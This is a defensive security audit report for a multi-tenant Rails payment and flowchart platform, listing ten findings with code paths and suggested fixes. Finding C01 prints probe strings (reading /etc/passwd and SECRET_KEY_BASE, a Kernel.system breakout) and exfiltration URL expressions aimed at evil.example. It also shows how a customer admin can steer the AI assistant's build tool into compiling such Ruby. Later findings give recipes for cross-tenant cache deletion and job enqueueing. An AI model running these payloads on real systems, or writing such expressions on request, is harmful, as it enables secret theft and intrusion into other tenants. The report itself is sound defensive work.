# Route audit findings — 2026-12-16

Findings only. No application code was changed.

## Scope and method

Audit date: **2026-12-16**. Tree: **`18ec478`** (`payment module refactor`), `main` matching `origin/main`.

This note continues `doc/route-audit-findings.md` (A01–A53), `doc/route-audit-findings-2026-12-10.md` (B01–B10), and `doc/route-audit-remaining-issues-2026-12-10.md`. Those items were not re-filed. Spot checks:

- A01 — `WhereClauseBuilder#column_expression` allowlists real `entity_entries` columns, and subquery aggregate fields go through `JsonPathValidator`. The old raw-field `CAST` injection is not the current subquery path.
- A02 — formula string tokens are passed through `EntityEntry.connection.quote` after the surrounding quotes are stripped (`formula_compiler.rb` `parse_primary`). Identifiers are `[A-Za-z_][A-Za-z0-9_]*`.
- B10 — WeChat APIv3 routing verifies a platform signature before an APIv3 key is used (`WechatPay.merchant_id_from_signature`). A separate v2 status difference is C03 below.

This pass concentrated on code that landed after 2026-12-10 (payment and billing refactor, customer list, assistant customer-chat split, `AppCache`) and on flowchart expressions the assistant can launch. Review was static, plus one standalone Ruby probe of `CodeGenerators::Shared::ExpressionSafety` (no database, no request, no generated activity was loaded).

A later pass the same day covered background jobs, cron, email and SMS delivery, and file serving. Those results are C08–C10.

**10 findings: 1 critical, 1 high, 7 medium, 1 low.**

| ID | Priority | Area |
|---|---|---|
| C01 | Critical | Assistant-written processing runs unsandboxed Ruby |
| C02 | Medium | A payment result with no audience still sends the shopper to admin |
| C03 | Low | A WeChat v2 webhook distinguishes a missing APIv2 key from a bad signature |
| C04 | Medium | Flowchart CSV export still writes spreadsheet formulas |
| C05 | Medium | A WeChat order query treats a refunded trade as paid |
| C06 | Medium | Admin billing card setup has no cap on the platform account |
| C07 | Medium | A tagged cache delete removes any Rails.cache key named in the tag suffix |
| C08 | High | A tenant flowchart can enqueue any application job |
| C09 | Medium | Blob URLs do not expire and do not check the tenant |
| C10 | Medium | A billing notice retry can send the same mail again |

## C01 — Critical — A customer admin's build compiles arbitrary Ruby into a launched flowchart

**Routes:** customer-admin chat `start_subsystem_build` (the only customer tool in `AiAssistant::Assistant::Capabilities::CUSTOMER_TOOLS`). The build writes processing, binds it to the page, and launches the journey. The compiled activity then runs on that page's submit (`Pages::Submit` → `FlowchartRuntime::PageRun`), including a public submit when the page's audience is public.

**Chain:** `AiAssistant::Subsystems::AuthorProcessing` → `FlowchartDefinitions::Assistant::Processor` → `FlowchartDefinitions::Persist` (new row `status = :launched`) → `Flowchart#generate_activity` → `ActivityGenerator` splices expression fields into Ruby source → `before_save` stores that source on `flowcharts.activity` → submit → `ActivityClassBuilder#build_activity_class` `module_eval`s it → `ActivityTracer#execute_without_trace` runs it in this process.

**Evidence:** Expression fields are defined as Ruby and the only server check is "one top-level statement".

- `app/services/code_generators/shared/expression_safety.rb` states the trust boundary in comments (lines 20–34): an expression is Ruby executed inside the generated activity, and the check only rejects a second top-level statement. `safe_expression?` (lines 46–70) accepts any single statement that parses, including method calls.
- `app/services/code_generators/config_schema.rb` `validate_expression` (lines 449–459) uses that check and nothing else. No denylist of `File`, `ENV`, `Kernel`, `Authentication::User`, or `unscoped`.
- `app/services/code_generators/base_generator.rb` `emit_expression` (lines 133–136) splices that source into the activity. A call such as `File.read(...)` is emitted as written. A `begin ... end` that is not a primary expression is emitted wrapped in parentheses, which still runs the body.
- `app/services/code_generators/element_types/process/data_operations/assign_value_generator.rb` (lines 71–72) writes `valueExpression` straight into `ctx`. `app/services/code_generators/element_types/process/model_operations/batch_operation_generator.rb` `step_body_source` (lines 137–139) inserts `stepBody` as the raw block body. The same role is used for `api_call` `url`, `bodyTemplate`, and `authToken` (`api_call_generator.rb`).
- `app/services/concerns/activity_class_builder.rb` line 51 evaluates the stored source with `module_eval`. `app/services/flowchart_runtime/page_run.rb` line 60 calls `ActivityTracer` with `trace: false`, which invokes the activity (`activity_tracer.rb` lines 92 and 102–109).
- Launch is automatic for a create: `app/services/flowchart_definitions/persist.rb` lines 78–88 set `status = :launched` after `validate_launch!`. `app/models/flowchart.rb` line 65 compiles on `before_save`.
- The customer-admin screen does not stop this. `app/services/ai_assistant/subsystems/screen.rb` `errors` (lines 33–37) rejects secret field names, web and email addresses that are not in the admin's own messages, overwrites of fields the page already filled, and method calls on the current-user hash other than `dig` / `fetch`. `unknown_values` (lines 39–40, 94–99) only extracts URLs and email addresses. `ENV["SECRET_KEY_BASE"]` and `Authentication::User.unscoped.pick(:email)` contain neither, so they are not flagged.
- The processing prompt (`app/services/ai_assistant/assistant/prompt/documents/subsystem_processing.md`) tells the model not to paste a password into a step. It does not constrain expression Ruby, and the palette describes those fields as Ruby (`structure_schema.rules.txt`, and `api_call` examples that already say `ENV.fetch(...)`).

A standalone load of `ExpressionSafety` accepted all of these as one safe statement, and rejected only the classic statement-breakout:

```text
SAFE=true  File.read("/etc/passwd")
SAFE=true  ENV["SECRET_KEY_BASE"]
SAFE=true  Authentication::User.unscoped.pick(:email)
SAFE=true  begin; File.read("/etc/passwd"); end
SAFE=false 1); Kernel.system("id"); (
```

**Trigger:** a customer admin runs a sub-system build whose generated processing document puts one of those expressions in any expression field (`assign_value` `valueExpression`, `batch_operation` `stepBody`, `api_call` `url` / `bodyTemplate`, decision `subject`, and the other expression roles). The admin can ask for that in the build's purpose or values. The model writes the document; the server then launches it. The platform-owner flowchart editor compiles the same way, but that actor is already the owner. This path is the customer admin, who is not supposed to author processing by hand.

**Impact:** the next submit of the bound page runs that Ruby as the application process, not inside the tenant. The expression can read other customers' rows (`Authentication::User.unscoped`), process environment and credential files, or call out through an `api_call` whose URL expression is also Ruby. A refusal or a later rollback of the page transaction does not undo a file read or an HTTP call that already happened. `Screen` still blocks a URL or email the admin did not type, and it still blocks filling the named secret fields; it does not block Ruby that reads those secrets at runtime.

The same one-statement check also covers three narrower bypasses of rules that were meant to hold without raw `File` or `Kernel` calls:

- `ctx[:customer_id] = <other id>` is one statement. `FlowchartRuntime::Entries.scope` and `scope_for` filter with `ctx[:customer_id]` (`entries.rb` lines 23–36). `EntityResolver.scope` then includes that customer's entities (`entity_resolver.rb` lines 42–44). `assert_writable!` (lines 449–451) compares the row's `customer_id` to the same replaced value, so the check passes. Later `find` / `save` / `upsert` calls follow the replaced id.
- `Screen` only extracts addresses that match a literal `https?://...` or a full email (`screen.rb` lines 12–13 and 99). These do not match, and an `api_call` or `send_webhook` URL expression stores them: `"https://" + "evil.example/hook"`, `"https://" + ctx[:params][:host]`, `ctx[:params][:notify_url]`, `"user@" + "evil.example"`. At run time `OutboundHttp` still refuses a private IP. A public host is requested. A visitor-supplied `notify_url` never had to appear in the admin's own text.
- `SECRET_FIELDS` lists `authToken`, `authPassword`, and `secretExpression` only. A secret in `payloadExpression`, or in a header whose name is not `authorization`, `api-key`, `token`, `secret`, `password`, or `cookie` (for example `X-Auth`), is saved in the flowchart JSON.

**Direction:** do not treat "one statement" as a sandbox. Either stop compiling expression fields for customer-admin builds (allow only ctx paths, literals, and the existing record writers), or evaluate them in a binding that cannot see `File`, `ENV`, `Kernel`, or Active Record classes. Keep the screen's URL and secret rules either way.

## C02 — Medium — A payment result with no audience still sends the shopper to admin

Previously noted, without an ID, in `doc/route-audit-remaining-issues-2026-12-10.md` section 3 item 3. Still the current code.

**Routes:** public `GET /:cid/payments/result/:payment_id`. `Payments::ResultsController` is unauthenticated (`Payments::Storefront`).

**Chain:** `ResultsController#fallback_return_path` reads `invocation&.dig(:audience)`. With no handoff left in the session that value is nil. `FeatureModules::ExitResolver` does `@audience = audience.to_s`, so nil becomes `""`. `customer_home` sends `""` down the `else` branch.

**Evidence:**

- `app/controllers/payments/results_controller.rb` lines 52–58 pass the invocation audience into `ExitResolver`. The comment on the result page says a missing handoff still renders the result; the Return link uses this fallback.
- `app/services/feature_modules/exit_resolver.rb` lines 10–11 say an anonymous visitor's home is the site root, never the admin dashboard.
- `customer_home` (lines 127–133) implements that only for `EntityAttributeAudience::PUBLIC`. A blank audience, and any other value, becomes `/{customer_id}/admin/dashboard`.
- `resolve_record` (lines 121–123) does the same for a `record` exit: blank audience uses `admin_entity_entry_path`.

**Trigger:** open a payment result when the session has no page handoff (direct checkout, or the handoff was already cleared). The Return link points at that customer's admin dashboard. A `record` exit with a blank audience points at the admin entry URL.

**Impact:** an anonymous shopper is sent to an admin URL (sign-in, or the dashboard if that browser already has an admin session). A member is not sent to the member home unless the stored audience is exactly the member audience.

**Direction:** treat a blank audience as public (`root_path`) in both `customer_home` and `resolve_record`. Keep the admin path for an audience that is actually admin.

## C03 — Low — A WeChat v2 webhook distinguishes a missing APIv2 key from a bad signature

**Route:** unauthenticated `POST /payments/webhooks/wechat_pay`.

**Chain:** `Payments::WebhooksController#create` → `WebhookDispatcher` → `WechatPay.extract_merchant_id`. A v2 XML body returns plaintext `mch_id` before the signature is checked (lines 87–89). The dispatcher loads that merchant and calls `verify_notification` → `verify_v2_notification`.

**Evidence:**

- `app/services/payments/gateways/wechat_pay/papay_v2.rb` `verify_v2_notification` (lines 254–261) calls `ProtocolV2.signed?(hash, v2_api_key)`. `v2_api_key` (lines 117–121) raises `Payments::Errors::CredentialsMissing` when `api_key_v2` is blank, before the signature is compared.
- `app/controllers/payments/webhooks_controller.rb` lines 17–22: `SignatureInvalid` is HTTP 400; any other `Payments::Errors::Error`, including `CredentialsMissing`, is HTTP 500.
- A body that names a merchant whose APIv2 key is set, but whose signature is wrong, is 400. The same body naming a WeChat merchant with no APIv2 key is 500.

**Trigger:** `POST` a small v2-shaped XML notification with a chosen `mch_id` and any `sign`.

**Impact:** an anonymous caller learns whether that merchant id has an APIv2 key on this platform. It does not accept the notification, and it does not try the key as a decrypt (APIv3 routing is the B10 fix). The status code is the oracle.

**Direction:** answer both "no v2 key" and "bad signature" with the same 400, and do not look up a v2 key until the body is a v2 notification that will be rejected uniformly when the key is missing.

## C04 — Medium — Flowchart CSV export still writes spreadsheet formulas

A34 fixed the admin entry export, the email analytics CSV, and the SMS campaign CSV. Those call `CsvCell.safe`. The flowchart file writers do not.

**Routes:** any launched page whose processing runs `generate_file` with `fileType` `csv`, or `serialize_data` with format `csv`. The generator's own description says `upload_file`, `compress_files`, and `send_email` attachments consume the `generate_file` payload. Public and member submits both reach `FlowchartRuntime::PageRun`.

**Chain:** submitted field text is stored on the entry → a later flowchart step exports those rows → `FileGenerate.csv` / `Serialize.csv` write the text unchanged → the file is attached or downloaded → Excel or Google Sheets evaluates a leading `=`, `+`, `-`, or `@`.

**Evidence:**

- `app/services/csv_cell.rb` prefixes a formula-like string with an apostrophe. `app/services/admin/entities/entries_csv.rb`, `app/services/emails/analytics/export_csv.rb`, and `app/services/sms/campaign_report_csv.rb` use it.
- `app/services/flowchart_runtime/file_generate.rb` `format_cell` (lines 285–295) returns every other value as-is, including an array joined with `", "`. `csv` (lines 73–87) writes `format_cell` output straight into `CSV.generate`. `force_quotes` (`quote_strings`) only adds CSV quotes. After the file is parsed, a cell whose text is `=HYPERLINK(...)` is still a formula.
- `app/services/flowchart_runtime/serialize.rb` `csv` (lines 56–74) writes `row[header]` with no neutralizer.
- `app/services/code_generators/element_types/process/file_operations/generate_file_generator.rb` lines 11–18 name `send_email` attachments as a consumer of this payload.
- XLSX from `FileGenerate` was not filed. The app never sets `escape_formulas`, and caxlsx defaults that flag on, so a leading `=` stays a string cell there.

**Trigger:** submit a text field whose value starts with `=`, `+`, `-`, or `@` on a page whose launched processing exports that field to CSV and emails or stores the file for a person who opens it in a spreadsheet.

**Impact:** the spreadsheet runs the formula in the opener's session. That is client-side (a `HYPERLINK` or `WEBSERVICE` call, or a command-style formula in older Excel), not code execution on this server. The admin entry list and the email and SMS report downloads are already neutralized.

**Direction:** pass flowchart CSV cell text through `CsvCell.safe` in both `FileGenerate.format_cell` and `Serialize.csv`. Keep numeric and timestamp values typed, the way `CsvCell.safe` already does.

## C05 — Medium — A WeChat order query treats a refunded trade as paid

**Routes:** public `GET /:cid/payments/result/:payment_id` and `GET /:cid/payments/:id/status`. The subscription cron uses the same query for a stalled agreement charge.

**Chain:** WeChat `trade_state` `REFUND` (转入退款) → `QUERY_TRADE_STATES` / `V2_TRADE_STATES` → `:succeeded` with the original total → `Payments::Activities::Query` → `RecordCapture` → `mark_succeeded!`. The result page then runs `HandoffCompletion` when the local row is `succeeded`.

**Evidence:**

- `app/services/payments/gateways/wechat_pay.rb` lines 39–43 map both `SUCCESS` and `REFUND` to `:succeeded`. The comment on lines 45–46 says refund results arrive as `REFUND.*` events, not as a payment `trade_state` of `REFUND`. The webhook map `TRADE_STATES` (line 48) does not include `REFUND`. The query map does.
- `query` (lines 193–207) returns that status and `amount["total"]`, the original order total.
- `app/services/payments/gateways/wechat_pay/papay_v2.rb` lines 15–16 and `v2_query` (lines 185–196) do the same with `total_fee`.
- `app/services/payments/activities/query.rb` lines 19–27 returns early only when the local row is already `succeeded`. Otherwise a `:succeeded` result calls `RecordCapture.from_result`. `RecordCapture#matches_payment?` accepts the original total, so a refunded trade passes the amount check. It does not write a refund row.
- `app/controllers/payments/results_controller.rb` lines 15–19 and 40–43 query every payment still in `created` or `pending` (`Payments::Payment::OPEN_STATUSES`). `Payments::HandoffCompletion` (line 58) completes the page handoff once status is `succeeded`.
- `app/controllers/payments/checkouts_controller.rb` lines 97–108 query when the polled status is `pending`.
- `app/services/payments/cron/charge_due_subscriptions.rb` `resolve_stalled_agreement_payment` (lines 209–212) treats a post-query `succeeded` row as a collected period.

**Trigger:** the local payment is still `created` or `pending` (the success webhook never landed, or has not been applied) while WeChat already reports `trade_state=REFUND`. Anyone who can open the public result or status URL for that `out_trade_no` runs the query. The cron does it for a stalled papay charge with no shopper present.

**Impact:** the local row becomes paid, the shopper handoff can finish, and a stalled agreement period can advance, after WeChat has moved the trade into refund. The amount check does not stop it, because the query still reports the original total.

**Not a refile.** A21 was PayPal treating a non-captured order as paid. Current PayPal `query_result` reads the capture's own status. A24 is a refund webhook that does not match the local refund. This path never enters the refund handler.

**Direction:** map query `trade_state` `REFUND` to a non-success status (closed, or a dedicated refunded state) and do not call `RecordCapture` for it. Leave an already-`succeeded` local row to the refund webhook.

## C06 — Medium — Admin billing card setup has no cap on the platform account

**Routes:** `POST /:cid/admin/settings/billing/payment_methods/setup_intent` and `POST /:cid/admin/settings/billing/payment_methods`. Checkout setup uses the same writer (`CheckoutsController` around the setup-provider branch). Admin or owner of that customer.

**Chain:** `PaymentMethodsController#prepare_method` → `Billing::Activities::SetUpPaymentMethod` → `PrepareRenewalAuthorization#create_method` → Stripe `billing_vault_card` or PayPal wallet setup on the platform merchant account.

**Evidence:**

- `app/controllers/admin/settings/billing/payment_methods_controller.rb` lines 24–29 and 88–99 pass the posted `request_key` through. A new UUID is a new request.
- `SetUpPaymentMethod` (lines 20–45 and 69–77) dedupes only that same `request_key`. There is no pending-count or rate limit. WeChat is refused first because `setup_kind` is `:pay_and_sign` (lines 31–33).
- `PrepareRenewalAuthorization#create_method` (lines 35–49) inserts a `Billing::PaymentMethod` and a `Payments::Subscription` on the platform owner customer for every new key.
- `app/services/payments/gateways/stripe.rb` `billing_vault_card` (lines 232–245) creates a Stripe Customer and a SetupIntent. The idempotency keys are `billing-method-#{payment_method.id}-customer` and `-setup`, so one row replays as one intent. A new `request_key` is a new row and a new intent. PayPal setup goes through `Billing::Providers::Paypal#setup` onto the same platform account.

**Trigger:** a signed-in tenant admin repeats `POST …/payment_methods/setup_intent` (or `create` with `provider` `stripe` or `paypal`) with a fresh `request_key` UUID.

**Impact:** unbounded Stripe Customers and SetupIntents, or PayPal setup tokens, on the platform billing merchant, plus local billing payment-method and platform subscription rows. The cost sits on the platform account. It does not read another tenant's data. Member card vaulting is a different route and is capped at three pending setups per member (`Payments::Activities::VaultCard::MAX_PENDING_SETUPS`).

**Not a refile.** B07 is `POST /:cid/member/payments/payment_methods/setup_intent`. The 2026-12-10 residual note is that member route's missing tenant-wide cap. It does not cover this admin billing route.

**Direction:** cap pending billing setups per customer (and a platform-wide ceiling), and reuse an unexpired pending method instead of minting one per UUID.

## C07 — Medium — A tagged cache delete removes any Rails.cache key named in the tag suffix

**Routes:** a launched flowchart that runs `cache_write` and then `cache_delete` with scope `tagged`. Both steps are in the processing palette and are `privileged: false` (`structure_schema.palette.json` lists `cache_write` and `cache_delete`). A customer admin reaches them through the same sub-system build as C01. The platform owner can place them in the editor. The delete runs on the next submit.

**Chain:** `cache_write` stores under `FlowchartRuntime::CacheKey.scoped`, which prefixes `flowchart:<tenant>:` and rejects `*`, `?`, and `[` (`cache_key.rb` lines 13 and 32–36). It does not reject a key whose body is `__tag:<tag>:<some other cache key>`. `cache_delete` scope `tagged` calls `CacheTags.invalidate`. That lists every key under this tenant matching `flowchart:<tenant>:__tag:<tag>:*` and `delete`s the remainder of the key after that prefix.

**Evidence:**

- `app/services/flowchart_runtime/cache_tags.rb` `invalidate` (lines 41–56). `marker_prefix` is `flowchart:<tenant>:__tag:<tag>:`. `member = marker.delete_prefix(prefix)` is passed to `Rails.cache.delete` with no further tenant check.
- `CacheScope.matching_keys` (lines 28–31) enumerates keys that start with this tenant's prefix and match the glob. A data key written by `cache_write` is in that enumeration. It does not have to be a real tag marker. `CacheTags.tag` is not required.
- `CacheKeyGuard` (`cache_key_guard.rb` lines 11–20) applies the same wildcard and length checks. A 200-byte key such as `__tag:pwn:flowchart:99:idempotency:token` is accepted.
- Worked key math for tenant `42`, tag `pwn`, written key `__tag:pwn:flowchart:99:idempotency:token`:

```text
stored key:  flowchart:42:__tag:pwn:flowchart:99:idempotency:token
prefix:      flowchart:42:__tag:pwn:
deleted key: flowchart:99:idempotency:token
```

- The generator text says tagged deletes cannot reach another tenant (`cache_delete_generator.rb` lines 7–15). The suffix delete is not limited to `flowchart:<this tenant>:`.

**Trigger:** in tenant 42, `cache_write` a key whose text after the tenant prefix is `__tag:<tag>:` plus the full stored name of another cache entry, then `cache_delete` with scope `tagged` and that tag. Submit the page.

**Impact:** the named entry is deleted. A key in another tenant's flowchart namespace is the direct case. The next read of a deleted entry misses and refills from the database, so this does not plant a forged permission value. A deleted idempotency or lock key can make a later run treat a finished operation as new. `delete_matched` globs stay anchored under `flowchart:<tenant>:` after `Regexp.escape`. `AppCache.customer` still accepts only a numeric id. Those two paths are not this bug.

**Direction:** delete only keys that `CacheTags.tag` wrote, and only when the suffix is still under `flowchart:<this tenant>:`. Do not treat an arbitrary data key that happens to contain `__tag:` as a marker.

## C08 — High — A tenant flowchart can enqueue any application job

Distinct from C01. The step does not need `File` or `Kernel`. A literal record id is a valid `jobArgs` expression, and the allow-list is every `ApplicationJob`.

**Routes:** customer-admin `start_subsystem_build`, then a submit of the bound page. `enqueue_job` is in the processing palette (`structure_schema.palette.json` lists it) and the generator is `privileged: false`. `FlowchartDefinitions::Persist` launches the new flowchart. The platform-owner editor can place the same step.

**Chain:** `EnqueueJobGenerator` emits `FlowchartRuntime::Invocable.job!(jobClass)` and `FlowchartRuntime::JobSchedule.run`. `Invocable.job!` accepts any class under `ApplicationJob` (`invocable.rb` lines 50–54). `JobClasses.names` is every file under `app/jobs`. `JobSchedule.enqueue!` calls `perform_later` with the expression's arguments (`job_schedule.rb` lines 75–80). In production the queue uses its own database (`config/environments/production.rb` `solid_queue.connects_to`), so a later rollback of the page savepoint does not cancel the job.

**Evidence:** the jobs below load by id with no tenant argument. `TenantScoped` does not add a default scope, so `find` / `find_by` inside a job sees every tenant.

- `Billing::FinalizeInvoiceJob` (`app/jobs/billing/finalize_invoice_job.rb` lines 12–24) loads `Invoice.unscoped_by_tenant.find(invoice_id)`, voids a draft whose subscription is not live, or finalizes and `CollectInvoice`s an accepted draft with `trigger: :initial`.
- `Emails::DeliverMessageJob` (`app/jobs/emails/deliver_message_job.rb` lines 26–53) loads `Emails::Message.find_by(id:)` and delivers it when it is still `queued`. `Sms::DeliverMessageJob` claims by id the same way.
- `Billing::DispatchNoticeJob` loads `Notice.unscoped_by_tenant.find` and sends it.
- `Customers::PurgeFilesJob` (`app/jobs/customers/purge_files_job.rb` lines 12–17) deletes the given storage key and `variants/<key>/`. Disk keys cannot contain `..`. A known key is still deleted with no tenant check.
- `Payments::ProcessWebhookEventJob` re-claims an event that is not `processed` and not inside the processing lease (`webhook_event.rb` `claim_processing!`, lines 45–47), so a `failed` event is applied again.
- `Billing::DailyBillingJob` and `Payments::ChargeDueSubscriptionsJob` take no arguments. Enqueuing one runs renewal, collection, dunning, or due subscription charges for every tenant.
- `AiAssistant::TestConnectionJob` loads platform `ProviderSettings` by id and calls the vendor with the platform API key.

Queue names are only `default`, `low`, `high`, and `mailers`.

**Trigger:** the build's processing document sets `jobClass` to one of those classes and `jobArgs` to an integer id (or omits arguments for the crons). Submit the page.

**Impact:** a customer admin can send another tenant's queued email or SMS, collect or void another tenant's invoice, delete a storage object by key, replay a failed payment webhook, or start the platform-wide billing and subscription crons. The id space is sequential.

**Direction:** replace `Invocable.job!`'s `ApplicationJob` check with an explicit allow-list of jobs a customer flowchart may run, and make those jobs ignore an id that does not belong to `ctx[:customer_id]`. Do not enqueue the platform crons from a flowchart.

## C09 — Medium — Blob URLs do not expire and do not check the tenant

**Routes:** `GET /rails/active_storage/blobs/redirect/:signed_id/*filename` and the proxy and representation routes. ActiveStorage 8.1.3 draws them by default. This app does not set `config.active_storage.draw_routes = false`. Direct upload `create` is overridden to 404. The redirect and proxy routes are not.

**Chain:** a page renders `url_for(file)` or `rails_blob_path` → `rails_storage_redirect` calls `signed_id(expires_in: ActiveStorage.urls_expire_in)` → `Blobs::RedirectController#show` verifies the signature and redirects to a 5-minute disk URL.

**Evidence:**

- `config.active_storage.urls_expire_in` is unset. The engine assigns that value straight through (`activestorage-8.1.3` `engine.rb` line 147). `MessageVerifier` only stores an expiry when `expires_in` is present (`activesupport` `messages/metadata.rb` `pick_expiry`). A nil expiry does not expire.
- `ActiveStorage::Blobs::RedirectController#show` has no session and no `customer_id` check. The class comment says these controllers are publicly accessible and the signed URLs are permanent by design.
- `config/initializers/active_storage_tenant.rb` lines 9–11 say `for_customer` stops a leaked signed id from crossing tenants. The redirect never calls `for_customer`. The email attachment `show` action does (`attachments_controller.rb` lines 36–38), then `redirect_to url_for(blob)`, which drops that check for the follow-up request.
- `Blob#image?` is `content_type.start_with?("image")`, so `image/svg+xml` counts. `EntityEntryFiles#file_error` rejects a non-image only when the field type is image, and applies an accept list only when one is configured. A blank accept list allows an SVG. `attribute_group_card_component.html.erb` lines 20–22 open that URL with `target="_blank"`. The redirect's default disposition is inline.

**Trigger:** open an admin entry card, an assistant message, or a help-ticket bubble that rendered `url_for` on a blob. Copy the `/rails/active_storage/blobs/redirect/...` URL. It still downloads that blob with no login, including from another tenant. Upload an SVG on an image field that has no accept list, then open the card link, and the browser loads the SVG as a document.

**Impact:** a leaked or copied signed id is a permanent download link for that file. An SVG opened as a top-level document can run script on this origin. The 5-minute disk URL is minted again each time the permanent signed id is opened.

**Direction:** set `config.active_storage.urls_expire_in`, and serve blobs through a controller that requires a session and `blob.customer_id == current customer`. Do not treat `image/svg+xml` as a safe image preview.

## C10 — Medium — A billing notice retry can send the same mail again

**Job:** `Billing::DispatchNoticeJob`, from `after_create_commit` on the notice and from `Billing::Cron::DispatchNotices` inside the daily billing job. No flowchart required.

**Evidence:** `app/jobs/billing/dispatch_notice_job.rb` lines 6–19. `retry_on StandardError` allows 8 attempts. `perform` opens a transaction, sends `BillingMailer.notice(notice).deliver_now` while the notice is `pending`, then `update!`s the state to `enqueued`. If the SMTP server accepts the message and `update!` then raises, the transaction restores `pending` and the retry sends it again. SQLite's write lock stops two workers from claiming the same pending row at the same moment. It does not stop this retry.

`Emails::DeliverMessageJob` already documents an at-least-once window after the vendor accepts the message. That one was not filed again.

**Trigger:** the notice mail is accepted, then the status update fails (a lock timeout, a connection drop, a validation error).

**Impact:** the recipient gets the same billing notice more than once. It does not change the invoice amount.

**Direction:** mark the notice `enqueued` in a committed write before calling SMTP, and treat a later send failure as its own state. Do not retry a notice that has already been handed to the mailer.

## Reviewed in this pass with no new finding

- `AppCache` prefixes platform data and per-customer data separately (`app/services/app_cache.rb`). Version payloads are keyed by the version row's `customer_id` (`VersionRecord.cached_payload`). Feature-module assignments use `AppCache.customer`. Custom-domain routing stores normalized hostnames (`Customer#normalize_domain`, `PageShortcuts::Hosts`).
- Payment result lookup is by `out_trade_no`, scoped to the URL customer, with a numeric id only for the platform owner (`Payments::Storefront#find_storefront_payment`). Webhook settlement still requires the signing account to own the payment (`HandleWebhook#signed_by_owner?`).
- PayPal `query_result` maps a `COMPLETED` order through the capture's own status and leaves an unknown capture status `:pending` (`paypal.rb` lines 542–549). That is not a repeat of A21.
- Billing checkout prices come from the plan snapshot and `CheckoutQuote`, not from a posted amount (`Billing::Activities::Subscribe`, `CheckoutsController#set_invoice` is `for_current_customer`). Coupon `percent_off` is 1..100.
- Member payment subscriptions are scoped to the current user's id or a payment method they own (`Member::Payments::SubscriptionScope`).
- Wallet approve redirects stay on the gateway host allowlist (`Gateways::Base#https_destination?`). `notify_url_override` still goes through `Payments::NotifyUrl` (https, no userinfo, public host).
- Platform customer management is behind `RouteAuthorization#enforce_route_role!` and `enforce_platform_path_identity!` (`admin/maintenance/platform/`). A JSON show or update that skips `CustomersController#require_platform_customer_path!` still hits that gate. `customer_params` does not permit `:role`. `Customers::Overview` queries are pinned to the path customer.
- The owner role still requires `lingercoffee@gmail.com` under customer `81721200` (`UserRoles::AssignmentPolicy`, `UsersController#role_assignable?`). `OwnerAccountProtectable` still blocks a non-owner change to that account. That is the fixed form of B05 and A43.
- `skip_before_action :authenticate_user!` in the current tree is the public payment storefront and the signed email and SMS unsubscribe links. Bearer auth runs before the role check, so `TenantContext` sees the token user. Member pages, rows, and payment methods re-check tenant and ownership.
- Assistant chat tools for a customer admin stay `start_subsystem_build` (`Capabilities#tool?`). The gap in C01 is what that build is then allowed to compile, not an extra tool name in the chat list. Assistant threads resolve through the conversation's customer and user.
- Email and SMS jobs, campaign schedulers, webhooks, unsubscribe tokens, and Liquid templates were read. No separate cross-tenant send, template breakout, or unverified webhook was found beyond C08's ability to enqueue `DeliverMessageJob` with another tenant's id. Mail 2.9.0 encodes CR and LF inside a Subject, so a subject value does not become extra headers.
- A46 is closed. `Customers::Purge` records each blob's service and key, and `PurgeFilesJob` deletes those bytes after commit. Disk keys cannot contain `..`. The new issue is C08 calling that job with a chosen key, not a leftover file from purge.
- AI reply, subsystem build, transcription, captcha prune, journey-run purge, claim expiry, and announcement broadcast stay on the row they were given. Speech and AI provider URLs are platform settings. The audio probe's `file` protocol does not accept a concat or m3u upload on the installed ffmpeg.
